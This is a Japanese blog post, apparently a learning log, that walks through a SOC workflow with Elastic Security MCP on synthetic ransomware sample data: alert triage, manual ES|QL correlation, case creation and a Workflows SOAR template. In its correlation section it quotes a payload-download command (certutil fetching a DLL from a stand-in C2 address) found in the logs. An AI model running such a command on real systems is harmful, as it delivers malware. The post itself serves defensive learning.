# Elastic Security MCP で SOC の一連の流れを体感する

> 検知 → 相関 → トリアージ → 対応（SOAR）、そして Agentic SOC へ。
> Claude Code から Elastic Security MCP を使い、サンプルデータで SOC ワークフローを一周した学習ログ。

---

## この記事について

セキュリティ運用（SOC）の現場では、日々大量のアラートが飛び交い、その中から本物の攻撃を見つけ出して対応する——という営みが繰り返されている。言葉では知っていても、実際に手を動かさないと腑に落ちない。

そこで **Elastic Security MCP**（Model Context Protocol 経由で Elastic Security を操作できるツール群）を使い、サンプルデータで **検知 → 相関 → トリアージ → 対応** の一連の流れを一周してみた。この記事はその記録であり、同時に「SOC とは何を・どういう順でやっているのか」「AI（Agentic SOC）は何を変えつつあるのか」を整理したノートでもある。

対象読者は、SIEM / SOAR / SOC といった言葉をなんとなく聞いたことはあるが、実際の流れがまだ像を結んでいない人。

---

## 登場するもの：Elastic Security MCP の11ツール

Elastic Security MCP は、SOC の各段階に対応した11個のツールを提供する。全体像は以下の通り。

| 段階 | ツール | 役割 |
|---|---|---|
| 準備 | `generate-sample-data` | ECS 準拠の攻撃サンプルと検知ルールを投入（17シナリオ） |
| 準備 | `list-ai-connectors` | AI 相関に使う LLM コネクターの一覧確認 |
| ① 検知 | `manage-rules` | 検知ルールの閲覧・作成・チューニング |
| 調査 | `threat-hunt` | ES\|QL で生イベントを横断調査するワークベンチ |
| ② 相関 | `generate-attack-discovery` | AI がアラート群を1つの攻撃ストーリーに相関 |
| ② 相関 | `triage-attack-discoveries` | 相関結果（攻撃ナラティブ）を承認/却下 |
| ② 相関 | `approve-discoveries` | 承認した相関を一括ケース化 |
| ③ トリアージ | `triage-alerts` | アラートを benign / suspicious / malicious 判定 |
| ③ トリアージ | `acknowledge-alerts-bulk` | 処理済みアラートを一括クリア |
| ④ 対応 | `create-case` | インシデント起票・アラート添付 |
| ④ 対応 | `manage-cases` | ケースの検索・状態管理（open/in-progress/closed） |

キーになるのは、これらが **SOC の「検知 → 相関 → トリアージ → 対応」という流れを丸ごと操作できる**ように並んでいること。以降、実際にこの順でたどっていく。

---

## 実際にたどった道筋

### STEP 1：サンプルデータの世界を用意する

`generate-sample-data` を呼ぶと、攻撃シナリオを選んで投入できる UI が開く。ランサムウェア、AWS 権限昇格、Okta 乗っ取りなど17種類。すべてのデータに `elastic-security-sample-data` タグが付くので、後で安全に一括削除できる。

次に `list-ai-connectors` で AI コネクター（相関に使う LLM）を確認したが、この環境では**未設定で空**だった。これは後の伏線になる——AI による自動相関（Attack Discovery）は LLM コネクターが前提なので、その部分は手作業で代替することになる。

### STEP 2：14個のアラートをトリアージする

`triage-alerts` でアラートを取得すると、7つの検知ルールから **14件のアラート**が上がっていた。内訳は critical 6・high 4・medium 4。

```
Suspicious Macro-Enabled Document Execution   (medium)  初期侵入
Cobalt Strike Beacon - Periodic C2            (high)    C2通信
Enumeration of Domain Admin Group             (medium)  偵察
Lateral Movement via PsExec to Multiple Hosts (high)    横展開
Credential Dumping - LSASS Access on DC        (critical) 認証情報窃取
Ransomware - Mass File Extension Modification  (critical) 暗号化
Ransomware - Volume Shadow Copy Deletion       (critical) 復旧阻害
```

これらを分析し、**全件を `malicious` / confidence: high** と判定した。判断の根拠は主に4つ：

1. **プロセス系譜** — `WINWORD.EXE → cmd.exe → rundll32.exe`。正常な Word はこう振る舞わない
2. **時系列** — 偵察→窃取→暗号化が1〜3分間隔で連続。人の正常操作ではありえない密度
3. **文脈** — `svchst.exe`（`svchost.exe` の偽装名）が `C:\ProgramData` から実行されている
4. **相関** — 単発なら「疑わしい」止まりでも、1本の攻撃チェーンに乗ると確信度が上がる

ここで大事なのは、**検知ルールは機械的に条件照合するだけ**で、その振る舞いが「この環境で本当に悪意か」は判断しないこと。その真偽（benign/suspicious/malicious）と優先度と対処を与えるのがトリアージだ。

### STEP 3：1件のインシデントとして起票する

`create-case` で critical のケースを作成し、14アラートすべてを添付した。攻撃タイムライン・影響範囲・推奨対応を記載。バラバラのアラートが、ここで初めて「1件のインシデント」になる。

### STEP 4：相関分析を手作業で再現する

AI コネクターが無いので、Attack Discovery が自動でやる「相関」を手作業で再現した。`threat-hunt` の ES\|QL で**アラートの下にある生イベント**まで降りる。

```sql
FROM logs-* METADATA _index
| WHERE @timestamp >= NOW() - 30 hours
| KEEP @timestamp, host.name, user.name, event.category, event.action,
       process.name, process.parent.name, process.command_line,
       destination.ip, destination.port, file.path, file.name
| SORT @timestamp ASC
```

すると、全アラートが**単一の親プロセス連鎖**でつながっていることが見えた：

```
OUTLOOK.EXE → WINWORD.EXE(invoice_Q4.docm) → cmd.exe → rundll32.exe
  → powershell.exe → PsExec.exe → PSEXESVC.exe → {mimikatz, svchst, vssadmin}
```

そして、**アラートだけを見ていたら見落としていた発見**が出た。これが相関分析の価値だ。

#### 発見1：暗号化されたサーバーが1台漏れていた（最重要）

生イベントでは、ランサムウェア本体 `svchst.exe` が **SRV-FILE01 と SRV-SQL01 を交互に**暗号化していた。ところが SRV-SQL01 の暗号化は**アラート化されておらず、作成したケースの影響範囲からも漏れていた**。復旧対象に SRV-SQL01 を追加する必要がある——これはアラートを個別に見ているだけでは絶対に気づけない。

#### 発見2：ペイロード配布元が C2 と同一だった

アラートは「WINWORD → cmd」までしか語らないが、生ログには `certutil -urlcache -split -f http://192.0.2.224/payload.dll` があった。**ペイロード配布元 = C2 サーバー**で、IOC が1つに収束する。

#### 発見3：封じ込めの起点が特定できた

偵察・横展開はサービスアカウント `svc_backup` に見えていたが、プロセスツリーでは `r.martinez` のログオンセッション下で動いていた（PsExec が `-s` で SYSTEM 昇格した結果、以降が別アカウント表記になった）。**封じ込めの起点は r.martinez の端末** WKSTN-RECV01 だと確定した。

---

## 概念の整理：SOC は2つの層でできている

ここまでの体験を、用語として整理しておく。

```
[生ログ] ──①検知層──→ [アラート] ──②相関層──→ [インシデント(ストーリー)]
          Detection Rule            Attack Discovery
```

### ① 検知層 = Detection Rule

生ログ1件ずつを条件照合し、怪しいものをアラートに昇格させる。**1ルール = 1つの疑わしい振る舞い**。攻撃全体は見ておらず、「点」でしか見ない。誤検知（False Positive）を必ず含む。

### ② 相関層 = Attack Discovery

バラバラのアラート＋生イベントを、親プロセス連鎖と時系列で**1本のストーリーに束ねる**。今回手作業でやったのがこれ。「点」を「線」にする。

### ③ トリアージ

「その振る舞いは、この環境・この文脈で本当に悪意か？」を判定する工程。決めるのは4つ：

- **classification**：benign（シロ・誤検知）/ suspicious（グレー・要調査）/ malicious（クロ・本物）
- **confidence**：判定の確信度
- **優先度**：深刻度 × 影響範囲
- **action**：次に取るべき具体的手当て

SOC で最も時間を食うのがここ。現実のアラートは**大半が benign** で、その山から本物を拾い出す作業に忙殺される（＝アラート疲れ）。

### ④ 対応 = SOAR

トリアージで「malicious・隔離すべき」と決まった後、その action を**人手を介さず実行する**のが SOAR（Security Orchestration, Automation and Response）。端末隔離・アカウント無効化・IP ブロック・通知など。今回作成した `create-case` は、この対応の入口を自動化したものにあたる。

---

## Workflow と template：SOAR をコードにする

### Workflow はネイティブ SOAR

Elastic には **Workflows** という機能がある（9.4 で GA）。YAML で「アラートが来たらこう動け」を書く、**SIEM に内蔵された SOAR エンジン**だ。

従来の SOAR（Splunk SOAR、Tines 等）は SIEM の**外に置く別製品**だった。Elastic Workflows はそれを**中に内蔵**した点が新しい。だから Elastic は "No SOAR required"（別建ての SOAR 製品は要らない）と言う。「SOAR が不要」ではなく「**別製品を買わなくても中の Workflow が SOAR をやる**」という意味だ。

Workflow は3つの要素でできている：

- **trigger** — いつ動くか（`alert` / `scheduled` / `manual`）
- **steps** — 何をするか（トリアージ・エンリッチ・ケース作成・隔離・通知）
- **data flow** — 情報の受け渡し（`{{ event }}` `{{ steps.xxx.output }}` を Liquid テンプレートで参照）

### template は「配れる Workflow」

[elastic/workflows](https://github.com/elastic/workflows) リポジトリには2種類の YAML がある。ここが混乱しやすいポイント：

| | `examples/` | `library/`（= template） |
|---|---|---|
| 正体 | コピペ用の参考実例 | Kibana にワンクリックでインストールできる製品テンプレート |
| 目印 | 普通のワークフロー | 先頭に `template-metadata:` ブロックがある |
| パラメータ | ハードコード | インストールフォームでコネクター等を差し込む |

つまり **template = 「メタデータ＋差し込みフォーム」を被せて、誰でも安全にインストールできる形にした Workflow**。公式の `ip-reputation-check` テンプレートを見ると、`install.form` でユーザーに AbuseIPDB コネクターを選ばせ、その値が `{{ install.form.* }}` 経由で本体に刺さる仕組みになっている。

### 今日の体験を1本の Workflow にすると

手作業でやった「相関 → トリアージ → ケース作成」＋「対応の実行」は、1本の YAML に束ねられる。実際に今回のランサムシナリオ用テンプレートを自作した（抜粋）：

```yaml
template-metadata:            # これが付くと Kibana にインストール可能テンプレートとして並ぶ
  slug: ransomware-auto-response
  availability: ">=9.4.0"
  categories: [response, investigation]
  install:
    form:
      - { name: ai-connector, inputType: connector, connectorType: .inference }
      - { name: slack-webhook, inputType: text }

triggers:
  - type: alert               # 検知ルールが発火したら自動起動

steps:
  - name: for_each_alert
    type: foreach
    foreach: event.alerts
    steps:
      - name: triage_ai       # ① AIで相関・トリアージ（手作業した所をAIが代行）
        type: kibana.request
        # → security_ai_assistant に攻撃分析を依頼
      - name: create_case     # ② ケース起票
        type: cases.createCase
      - name: add_alert_to_case  # ③ アラート添付
        type: cases.addAlerts
      - name: isolate_if_critical  # ④ criticalなら隔離（条件付き実行）
        type: if
        condition: "{{ ... severity == critical }}"
      - name: notify_slack    # ⑤ Slack通知
        type: http
```

今日 SOC アナリスト役として手でやった作業が、そのまま YAML の各ステップに対応している。違いは1つだけ——**人がボタンを押す代わりに、アラートが出た瞬間に機械が上から順に全部やる**。夜中でも週末でも数秒で。これが SOAR の実体だ。

---

## 課題 → AI の対応 → これから

最後に、この一連の流れを「SOC が抱えてきた課題」という視点で俯瞰する。

### これまでの課題

1. **アラートの洪水（アラート疲れ）** — 1日数千〜数万のアラート。大半は誤検知で、本物が埋もれる
2. **「点」しか見えない** — 攻撃を1本に束ねるのは人間の頭の中。熟練者の暗黙知に依存
3. **対応が遅い・属人的・24時間回らない** — 攻撃者が最も動く夜間・週末に人が薄い
4. **従来 SOAR が重い** — 別製品で高価・複雑・データから遠い（API 往復で遅い）

### AI が今どう解いているか

| 課題 | AI の対応 |
|---|---|
| アラート洪水 | AI がアナリストが開く前に一次トリアージし、benign を自動クローズ |
| 点しか見えない | Attack Discovery が点在アラートを1本の攻撃チェーンに自動相関 |
| 対応が遅い | Workflow（ネイティブ SOAR）が判定後の対応をデータの隣で自動実行 |
| SOAR が重い | SIEM 内蔵・YAML・template でワンクリック再利用 |

キモは **「決定論 × AI」のハイブリッド**。全部を AI に丸投げするのではなく、確定的な ES\|QL クエリ（毎回同じ結果）＋専門 AI エージェント＋最終レビュー AI を組み合わせる。Elastic の InfoSec チームの実例では、**従来30分かかった調査が3分未満**になったという。Workflow の `if`/`foreach` が「確実にやる骨格」、AI ステップが「判断が要る肉」だ。

### これから：Agentic SOC

2026年は「エージェント型 SOC（Agentic SOC）」元年と各社が位置づけている。方向性は3つ：

1. **主語が「アラート管理」から「攻撃の無力化」へ変わる** — 人が見るのは AI が束ねた「攻撃」だけ。ノイズは目に入る前に消える
2. **copilot（相談相手）から agent（自律実行者）へ** — アラートが来たら人を待たず、調査→判断→対応まで自分で回す閉じたループ
3. **透明性が必須要件になる** — 全自動化の怖さ（誤って正常端末を隔離等）に対し、すべての判断に根拠・引用・追跡可能性を付ける

その世界での Workflow / template の役割は明確だ。**Workflow は AI エージェントの「手足」であり「ガードレール」**（ここまで自律、ここは条件分岐で人間確認、を宣言的に定義する器）。**template はベストプラクティスの流通単位**（優れた対応手順を組織や業界を超えて配布・インストールできる）。

平たく言えば——**熟練アナリストが頭と手でやっていた「点を線にして潰す」作業を、AI が束ね、Workflow が実行し、template が横展開する**。今回手で一周した流れが、そのまま自動で・24時間・組織横断で回る、というのが向かっている先だ。

---

## まとめ

- SOC は **検知（点）→ 相関（線＝ストーリー）→ トリアージ（真偽と優先度の判断）→ 対応（SOAR）** の流れでできている
- **検知ルールは点しか見ない**。それを線に束ねる相関、文脈で真偽を決めるトリアージ、対処を実行する SOAR——各層に役割がある
- 相関分析は本物の価値を生む。今回、手作業の相関で **アラート化されていなかった SRV-SQL01 の暗号化**を発見した
- **Workflow は SIEM 内蔵の SOAR エンジン**、**template はそれを配れる形にしたもの**
- AI は主に **相関とトリアージ**を肩代わりし、SOC を「アラート管理」から「攻撃の無力化」へと変えつつある

言葉だけ知っていた SOC の全体像が、サンプルデータを一周することで像を結んだ。次は AI コネクターを設定して、この記事で手作業した相関を Attack Discovery に、自作した Workflow を実環境で——という続きに進みたい。

---

## 参考リンク

- [elastic/workflows（GitHub）](https://github.com/elastic/workflows)
- [Why 2026 is the Year to Upgrade to an Agentic AI SOC（Elastic Security Labs）](https://www.elastic.co/security-labs/why-2026-is-the-year-to-upgrade-to-an-agentic-ai-soc)
- [Alert triage in under 3 minutes with Elastic's agentic SOC（Elastic Security Labs）](https://www.elastic.co/security-labs/alert-triage-agentic-soc-elastic-workflows)
- [Security Automation with Elastic Workflows: From Alert to Response（Elastic Security Labs）](https://www.elastic.co/security-labs/security-automation-with-elastic-workflows)
- [AI for Security Operations and SOC Teams（Elastic Security）](https://www.elastic.co/security/ai)

---

*この記事は Claude Code と Elastic Security MCP を使った学習セッションの記録です。扱ったデータはすべて `generate-sample-data` による合成サンプルであり、実在のホスト・認証情報は含まれません。*
